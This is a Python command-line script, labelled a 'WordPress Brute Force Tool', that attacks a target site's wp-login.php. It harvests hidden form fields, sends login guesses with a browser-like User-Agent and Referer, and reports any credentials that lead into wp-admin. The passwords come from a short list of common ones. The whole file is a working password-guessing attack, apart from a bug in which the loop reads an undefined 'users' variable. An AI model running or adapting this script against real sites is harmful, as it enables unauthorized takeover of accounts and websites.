#!/usr/bin/env python3
import requests
import re
import time
import sys
import argparse

def log(msg, level="info"):
    symbols = {"info": "[*]", "ok": "[✓]", "err": "[-]", "boom": "[💥]", "warn": "[!]"}
    print(symbols.get(level, "[*]") + " " + msg)

class WPBrute:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip('/')
        self.login_url = self.base_url + "/wp-login.php"
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Referer": self.base_url + "/",
        })

    def try_login(self, username, password):
        try:
            resp = self.session.get(self.login_url, timeout=10)
            if not resp: return None
            hidden_fields = {}
            for match in re.findall(r'<input[^>]*name=["\']([^"\']+)["\'][^>]*value=["\']([^"\']*)["\']', resp.text):
                hidden_fields[match[0]] = match[1]
            data = {"log": username, "pwd": password, "wp-submit": "Log In", "testcookie": "1"}
            data.update(hidden_fields)
            resp = self.session.post(self.login_url, data=data, allow_redirects=False, timeout=10)
            if "wordpress_logged_in" in str(self.session.cookies) or (resp.status_code == 302 and "wp-admin" in resp.headers.get("Location", "")):
                return True
            return False
        except:
            return None

def main():
    parser = argparse.ArgumentParser(description="WordPress Brute Force Tool")
    parser.add_argument("url", help="Target WordPress URL")
    parser.add_argument("-u", "--users", nargs="+", required=True, help="Usernames")
    args = parser.parse_args()
    scanner = WPBrute(args.url)
    passwords = ["admin", "password", "123456", "12345678"] # Simplified for PoC
    for user in users:
        for pwd in passwords:
            if scanner.try_login(user, pwd):
                log(f"FOUND: {user}:{pwd}", "boom")
                return
    log("Finished.", "info")

if __name__ == "__main__":
    main()
